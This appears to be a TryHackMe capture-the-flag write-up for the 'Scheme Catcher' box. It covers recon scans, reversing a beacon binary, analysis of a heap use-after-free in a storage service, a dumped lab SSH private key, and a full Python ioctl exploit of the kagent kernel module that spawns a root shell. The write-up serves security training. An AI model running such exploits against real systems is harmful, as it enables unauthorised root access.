# Scheme Catcher
![1](1.png)
![2](2.png)

# solution
Start with nmap

## nmap
```
$nmap -p- -A -v 10.48.189.236
Starting Nmap 7.95 ( https://nmap.org ) at 2026-09-03 11:29 IST
Not shown: 65532 closed tcp ports (conn-refused)
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH 9.6p1 Ubuntu 3ubuntu13.14 (Ubuntu Linux; protocol 2.0)
| ssh-hostkey: 
|   256 c6:8e:1e:af:0a:2b:94:7b:3d:43:3e:41:54:0f:44:46 (ECDSA)
|_  256 9a:d5:54:41:e7:ad:d4:c1:a8:25:f4:ce:f4:75:75:8d (ED25519)
80/tcp   open  http    Apache httpd 2.4.58 ((Ubuntu))
|_http-title: Under Construction
| http-methods: 
|_  Supported Methods: GET POST OPTIONS HEAD
|_http-server-header: Apache/2.4.58 (Ubuntu)
9004/tcp open  unknown
| fingerprint-strings: 
|   DNSStatusRequestTCP, DNSVersionBindReqTCP, GetRequest, HTTPOptions, Help, JavaRMI, Kerberos, RPCCheck, RTSPRequest, SSLSessionReq, TLSSessionReq, TerminalServerCookie: 
|     Payload Storage Malhare's
|     Version 4.2.0
|     >>Invalid option
|   GenericLines, NULL: 
|     Payload Storage Malhare's
|_    Version 4.2.0
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Service detection performed. Please report any incorrect results at https://nmap.org/submit/ .
Nmap done: 1 IP address (1 host up) scanned in 36.10 seconds
```

then dirsearch
## dirsearch
```
$dirsearch -u 10.48.189.236 -e *
/usr/lib/python3/dist-packages/dirsearch/dirsearch.py:23: DeprecationWarning: pkg_resources is deprecated as an API. See https://setuptools.pypa.io/en/latest/pkg_resources.html
  from pkg_resources import DistributionNotFound, VersionConflict

  _|. _ _  _  _  _ _|_    v0.4.3
 (_||| _) (/_(_|| (_| )

Extensions: 1.png | HTTP method: GET | Threads: 25 | Wordlist size: 9481

Output File: /home/mayomacam/Documents/tryhackme/scheme-catcher/reports/_10.48.189.236/_26-09-03_11-29-11.txt

Target: http://10.48.189.236/

[11:29:11] Starting: 
[11:29:13] 403 -  278B  - /.ht_wsr.txt
[11:29:13] 403 -  278B  - /.htaccess.bak1
[11:29:13] 403 -  278B  - /.htaccess.orig
[11:29:13] 403 -  278B  - /.htaccess.sample
[11:29:13] 403 -  278B  - /.htaccess.save
[11:29:13] 403 -  278B  - /.htaccess_sc
[11:29:13] 403 -  278B  - /.htaccess_extra
[11:29:13] 403 -  278B  - /.htaccessBAK
[11:29:13] 403 -  278B  - /.htaccess_orig
[11:29:13] 403 -  278B  - /.htaccessOLD2
[11:29:13] 403 -  278B  - /.htaccessOLD
[11:29:13] 403 -  278B  - /.htm
[11:29:13] 403 -  278B  - /.html
[11:29:13] 403 -  278B  - /.httr-oauth
[11:29:13] 403 -  278B  - /.htpasswd_test
[11:29:13] 403 -  278B  - /.htpasswds
[11:29:25] 301 -  312B  - /dev  ->  http://10.48.189.236/dev/
[11:29:25] 200 -  457B  - /dev/
[11:29:37] 403 -  278B  - /server-status
[11:29:37] 403 -  278B  - /server-status/

```

## port 80
![3](3.png)

then `/dev`,
![4](4.png)

### flag1
and download zip and extract it.
```
$tree 4.2.0/
4.2.0/
└── latest
    └── beacon.bin

2 directories, 1 file
```
and got flag1. in strings of .bin file.

while,
```
Command executed
/tmp/b68vC103RH
Failed to execute the command
Command exited with status: %d
Command terminated abnormally
Payload loaded
Socket creation failed
localhost
Connection failed
GET %s HTTP/1.1
Host: localhost
Connection: close
Failed to send HTTP request
Command deleted
Successfully deleted /tmp/b68vC103RH
Failed to delete /tmp/b68vC103RH
=== Menu ===
1. Execute command
2. Load payload
3. Delete command
4. Exit
Choose an option: 
Enter key: 
Hello %s!
socket failed
setsockopt
bind failed
listen
Socket server listening on port 4444...
accept
Received command: %s
Exit command received
Invalid command: %s
EastMass
Access denied.
Access granted! Starting socket server...
```

with this has a idea what's this is all about.

## port 9004
![5](5.png)

We can see that those options match with what we got from strings, 4 options.
![6](6.png)
but have no idea how it is working, so use ghidra.
not much was found.
while searching only word `EastMass` is different or can be pass like string.
so let's try running it,
![7](7.png)

but don't know what going on.
![8](8.png)

but it take input from that 4 option menu and presetup commands.
While using `strace` i was able to see what binary trying to do,
![9](9.png)

1. with first it trying to read file in `/tmp/b68vC103RH`.
2. with 2nd option it try to check something, i with strace i wann't able to get what or where it is sending request.
we need wireshark to capture network data.

## wireshark
![11](11.png)

need a server on port 80, and we get connection request in wireshark.
![10](10.png)

```
$sudo nc -nlvp 80
Listening on 0.0.0.0 80
Connection received on 127.0.0.1 39148
GET /7ln6Z1X9EF HTTP/1.1
Host: localhost
Connection: close
```

## /7ln6Z1X9EF
![12](12.png)

got flag2. And server files,


## 4.2.0-R1-1337-server - port 9004
This is a server binary with with library files.
![13](13.png)

this is port 9004 service.
and using ghidra decompile it,
```
undefined8 update(void)

{
  uint uVar1;
  uint uVar2;
  undefined8 uVar3;
  
  puts("idx:");
  uVar1 = read_opt();
  if ((uVar1 < 0xf9) && (*(long *)(chunks + (ulong)uVar1 * 8) != 0)) {
    puts("offset:");
    uVar2 = read_opt();
    if ((ulong)uVar2 < *(ulong *)(sizes + (ulong)uVar1 * 8)) {
      puts("data:");
      read(0,(void *)((ulong)uVar2 + *(long *)(chunks + (ulong)uVar1 * 8)),
           *(long *)(sizes + (ulong)uVar1 * 8) - (ulong)uVar2);
      uVar3 = 0;
    }
    else {
      puts("Offset too large!");
      uVar3 = 1;
    }
  }
  else {
    puts("Invalid idx");
    uVar3 = 0xffffffff;
  }
  return uVar3;
}
```

This update() function is a classic heap-chunk update primitive. The important part is that the program lets you choose an offset and then writes from that offset to the end of the recorded chunk size. It's more like kernal so similar buffer-overflow attack.

while with `ltrace` try to found loaded module,
```
$ltrace ./server
setvbuf(0x7fc58ae118e0, nil, 2, 0)                                                                                   = 0
setvbuf(0x7fc58ae125c0, nil, 2, 0)                                                                                   = 0
setvbuf(0x7fc58ae124e0, nil, 2, 0)                                                                                   = 0
puts("Payload Storage Malhare's\nVersio"...Payload Storage Malhare's
Version 4.2.0
)                                                                         = 40
puts("[1] C:"[1] C:
)                                                                                                       = 7
puts("[2] U:"[2] U:
)                                                                                                       = 7
puts("[3] D:"[3] D:
)                                                                                                       = 7
printf("[4] E:\n>>"[4] E:
>>)                                                                                                 = 9
__isoc99_scanf(0x55b2804a3008, 0x7ffdc16ae784, 0, 01
)                                                                 = 1
puts("size: "size: 
)                                                                                                       = 7
__isoc99_scanf(0x55b2804a3008, 0x7ffdc16ae754, 0, 0x7fc58ad2627440
)                                                    = 1
malloc(40)                                                                                                           = 0x55b2b1ff92a0
puts("[1] C:"[1] C:
)                                                                                                       = 7
puts("[2] U:"[2] U:
)                                                                                                       = 7
puts("[3] D:"[3] D:
)                                                                                                       = 7
printf("[4] E:\n>>"[4] E:
>>)                                                                                                 = 9
__isoc99_scanf(0x55b2804a3008, 0x7ffdc16ae784, 0, 02
)                                                                 = 1
puts("idx:"idx:
)                                                                                                         = 5
__isoc99_scanf(0x55b2804a3008, 0x7ffdc16ae764, 0, 0x7fc58ad26274zzzzzzzzzzzzzzzzz
)                                                    = 0
puts("Invalid idx"Invalid idx
)                                                                                                  = 12
puts("[1] C:"[1] C:
)                                                                                                       = 7
puts("[2] U:"[2] U:
)                                                                                                       = 7
puts("[3] D:"[3] D:
)                                                                                                       = 7
printf("[4] E:\n>>"[4] E:
>>)                                                                                                 = 9
__isoc99_scanf(0x55b2804a3008, 0x7ffdc16ae784, 0, 0)                                                                 = 0
puts("Invalid option"Invalid option
)                                                                                               = 15
+++ exited (status 0) +++
```

with this things become more, clear.
I get:
```
size:
idx:
offset:
data:
```
With this happens, we've confirmed the normal path.
## Understanding `main()`

From the disassembly of `main()` we can see that the program continuously asks for an option.

The important part is:

```asm
call   menu
call   read_opt
```

Then it compares the input with different values.

The functions are:

```text
1 -> create()
2 -> update()
3 -> delete()
4 -> exit
```

So the basic flow is:

```text
       menu
        |
        v
    read option
        |
   +----+----+----+
   |    |    |    |
   1    2    3    4
   |    |    |    |
create update delete exit
```

---

# `create()` Function

The decompiled `create()` looks like this:

```c
if (idx < 0x100) {
    puts("size: ");
    size = read_opt();

    if (size == 0) {
        puts("Size should be non-zero!");
    }
    else {
        ptr = malloc(size);

        chunks[idx] = ptr;
        idx++;

        sizes[idx] = size;
    }
}
```

The important thing here is that the program maintains two arrays:

```text
chunks[]
sizes[]
```

`chunks[]` stores the pointer returned by `malloc()`.

`sizes[]` stores the size of the allocation.

For example, when we create a chunk of size 40:

```text
create
size: 40
```

we get something like:

```text
chunks[0] = 0x559f65dc52a0
sizes[0]  = 40
```

So internally it is approximately:

```text
chunks
+-------+------------------+
|   0   | 0x559f65dc52a0  |
+-------+------------------+
|   1   | NULL             |
+-------+------------------+

sizes
+-------+------+
|   0   | 40   |
+-------+------+
|   1   | ...  |
+-------+------+
```

The program can create up to `0x100` entries.

`0x100` in decimal is:

```text
256
```

---

## `update()` Function

The interesting function is `update()`.

The decompiled code is:

```c
puts("idx:");
idx = read_opt();

if ((idx < 0xf9) && chunks[idx] != 0) {

    puts("offset:");
    offset = read_opt();

    if (offset < sizes[idx]) {

        puts("data:");

        read(
            0,
            chunks[idx] + offset,
            sizes[idx] - offset
        );
    }
}
```

There are three important values here:

```text
idx
offset
size
```

The program first chooses which chunk to update.

Then it chooses an offset inside that chunk.

Then it reads data into:

```c
chunks[idx] + offset
```

with a maximum length of:

```c
sizes[idx] - offset
```

For example:

```text
chunk size = 40
offset     = 0
```

then:

```text
read(..., 40)
```

If:

```text
offset = 10
```

then:

```text
read(..., 30)
```

So assuming `sizes[idx]` is correct, the `update()` function itself does not directly give us a normal out-of-bounds write.

---

## Testing With `ltrace`

I used:

```bash
ltrace ./server
```

This was useful because we can see calls such as:

```text
malloc()
read()
scanf()
free()
```

For example:

```text
malloc(40) = 0x559f65dc52a0
```

This confirms that the program allocated 40 bytes.

Then when updating:

```text
read(0, ..., 40) = 40
```

it reads exactly 40 bytes.

I tested it with:

```text
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
```

and the trace showed:

```text
read(0, ..., 40) = 40
```

So the update was writing the expected amount.

---

## Important Behaviour of `read()`

One thing I noticed during testing was that `read()` is different from `scanf()`.

For example, if the program does:

```c
read(0, buffer, 40);
```

it reads 40 bytes.

It does not care about lines or strings.

It also does not automatically add:

```text
\0
```

at the end.

This became visible when I entered more than 40 `z` characters.

The first 40 characters were consumed by `read()`.

The remaining characters stayed in stdin.

Then the program returned to the menu and tried:

```text
scanf("%d", ...)
```

but the next character was still:

```text
z
```

so `scanf()` failed and returned:

```text
0
```

This produced:

```text
Invalid option
```

The shell message after the program exited was not the server executing the `z` characters. Those were simply leftover input that the shell later interpreted as a command.

---

##`delete()` Function

The most interesting part is `delete()`:

```c
puts("idx:");
idx = read_opt();

if ((idx < 0xf9) && chunks[idx] != 0) {

    free(chunks[idx]);

    puts("deleted successfully");
}
```

The important thing is what happens after:

```c
free(chunks[idx]);
```

There is no code like:

```c
chunks[idx] = NULL;
```

and there is also no code clearing:

```c
sizes[idx]
```

So the pointer remains stored in the array even though the memory has already been freed.

Conceptually:

Before delete:

```text
chunks[0] = 0x559f65dc52a0
sizes[0]  = 40
```

After:

```c
free(chunks[0]);
```

the heap memory is freed, but the array can still contain:

```text
chunks[0] = 0x559f65dc52a0
sizes[0]  = 40
```

That pointer is now a dangling pointer.

This is the behaviour we need to investigate further because `update()` uses the pointer from `chunks[]`.

---

## Possible Use-After-Free

If the pointer really remains in `chunks[]`, the expected vulnerable sequence would be:

```text
create
   |
   v
chunk allocated
   |
   v
delete
   |
   v
chunk freed
   |
   v
pointer still stored
   |
   v
update
   |
   v
write through freed pointer
```

For example:

```text
create(40)
delete(0)
update(0)
```

If `update(0)` is still allowed after the delete, then it would use:

```c
chunks[0]
```

even though that memory has already been passed to:

```c
free()
```

That would give us a possible **Use-After-Free (UAF)** primitive.

---

## One Unexpected Result

During testing I tried:

```text
1
40
2
0
0
AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA
1
3
2
0
0
BBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBBB
3
0
4
```

The first allocation worked:

```text
malloc(40) = 0x559f65dc52a0
```

The first update also worked:

```text
read(..., 40) = 40
```

Then another allocation happened:

```text
malloc(3) = 0x559f65dc52d0
```

However, later:

```text
delete
0
```

returned:

```text
Invalid idx
```

This does not match what I expected from the decompiled `delete()`.

If `chunks[0]` still contained the allocated pointer, `delete(0)` should have reached:

```c
free(chunks[0]);
```

instead of:

```text
Invalid idx
```

So at this point I should **not assume the UAF is confirmed**.

The next step is to inspect the actual runtime values of:

```text
idx
chunks[0]
sizes[0]
```

with GDB.

This will tell us what is really happening instead of relying only on the decompiler.

---

## Current Understanding

At this point the important parts of the binary are:

```text
create()
    |
    +--> malloc(size)
    |
    +--> store pointer in chunks[]
    |
    +--> store size in sizes[]

update()
    |
    +--> select chunks[idx]
    |
    +--> check offset < sizes[idx]
    |
    +--> read() into chunks[idx] + offset

delete()
    |
    +--> free(chunks[idx])
    |
    +--> apparently does NOT clear chunks[idx]
```

The main vulnerability candidate is therefore:

```text
free()
  +
dangling pointer
  +
update()
  =
possible UAF write
```

But we still need to prove that with the real runtime state.

---


## user
So, The server binary implements a heap management service with three operations:
```
Main Menu:
  1. create <size>     - Allocate chunk on heap
  2. update <idx> <offset> <data> - Write to chunk (WITH OFFSET)
  3. delete <idx>      - Free chunk to tcache
  4. exit              - Quit
```

for more info, for next step see this file: [house of water](https://corgi.rip/posts/leakless_heap_1/)
while for this to work we also need [io_file](https://github.com/corgeman/leakless_research/blob/main/part_1/io_file.py).

and after running script, 
![15](15.png)

```
$ whoami
root
$ ls -als
total 7048
   4 drwxr-xr-x 1 root root    4096 Dec  2  2025 .
   4 drwxr-xr-x 1 root root    4096 Dec  2  2025 ..
   4 -rwxrwxrwx 1 root root     411 Dec  2  2025 id_rsa
   4 -rwxrwxrwx 1 root root      97 Dec  2  2025 id_rsa.pub
 804 -rwxrwxr-x 1 root root  822280 Dec  2  2025 ld-linux-x86-64.so.2
6196 -rwxrwxr-x 1 root root 6342160 Dec  2  2025 libc.so.6
  28 -rwxrwxr-x 1 root root   24601 Dec  2  2025 server
   4 -rwxrwxr-x 1 root root      51 Dec  2  2025 user.txt
$ cat user.txt
```

we got user flag.

## root
```
# id_rsa

-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACDa1BG0w5HKQLmBltbDeDk3ee2b0sVyFqu5L/V4jlSrPQAAAJib4ojYm+KI
2AAAAAtzc2gtZWQyNTUxOQAAACDa1BG0w5HKQLmBltbDeDk3ee2b0sVyFqu5L/V4jlSrPQ
AAAECuFWeJq3xX3/SaKB3EPHBPWUCB46sAj6ewL623eVpaMNrUEbTDkcpAuYGW1sN4OTd5
7ZvSxXIWq7kv9XiOVKs9AAAAD2FnZW50QHRyeWhhY2ttZQECAwQFBg==
-----END OPENSSH PRIVATE KEY-----

$ cat id_rsa.pub
ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAINrUEbTDkcpAuYGW1sN4OTd57ZvSxXIWq7kv9XiOVKs9 agent@tryhackme
```

next, 
```
$ env
HOSTNAME=bb21200fff81
SOCAT_PEERADDR=192.168.130.191
HOME=/root
OLDPWD=/var
SOCAT_PEERPORT=43286
SOCAT_SOCKADDR=172.18.0.2
SOCAT_VERSION=1.7.4.1
SOCAT_SOCKPORT=9004
PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
SOCAT_PID=953
PWD=/
SOCAT_PPID=1
```

while found keys try to  ssh,
![16](16.png)

and found fish terminal
![17](17.png)

try fish.
While finding files, found docker running,
![18](18.png)

while i can run 2 command as root,
```
agent@ip-10-48-153-13:/$ sudo -l
Matching Defaults entries for agent on ip-10-48-153-13:
    env_reset, mail_badpass, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin\:/snap/bin, use_pty

User agent may run the following commands on ip-10-48-153-13:
    (root) NOPASSWD: /usr/sbin/modprobe -r kagent, /usr/sbin/modprobe kagent
    (root) NOPASSWD: /bin/chmod 444 /dev/kagent
agent@ip-10-48-153-13:/$ 
```

and check next, 
![19](19.png)

The modprobe command is an intelligent Linux utility used to manage Loadable Kernel Modules (LKMs). Unlike older, lower-level tools like insmod and rmmod, modprobe understands module dependencies. It reads the database created by depmod to automatically load or unload any background modules required by the target driver.

* modprobe => Insert / Load  ==> Adds a module into the running Linux kernel. ===> Automatically loads all prerequisite modules first.
* modprobe -r => remove / unload ==> Safely cleans out a module from the kernel. ===> Automatically unloads any dependent modules if they are no longer in use.


```
from fcntl import ioctl
import struct, os, pty

IOCTL_UPDATE_CONF = 0x40933702
IOCTL_HEARTBEAT   = 0xc0b33701
IOCTL_EXEC_OP     = 0x133703

fd = os.open("/dev/kagent", os.O_RDONLY)

buf = bytearray(b"A"*16 + b"\x00"*144)
ioctl(fd, IOCTL_HEARTBEAT, buf)
leaked_session_key = buf[69:85]
leaked_op_ping_address = struct.unpack("<Q", buf[85:93])[0]

op_execute_address = leaked_op_ping_address + 0x320

new_config = b""
new_config += leaked_session_key
new_config += b"A"*16 # new agent_id
new_config += b"B"*16 # new session_key
new_config += struct.pack("<Q", op_execute_address) # new current_op

ioctl(fd, IOCTL_UPDATE_CONF, bytearray(new_config))

ioctl(fd, IOCTL_EXEC_OP)

pty.spawn("/bin/sh")
```

we got flag with this flag but i don't fully understand this yet.


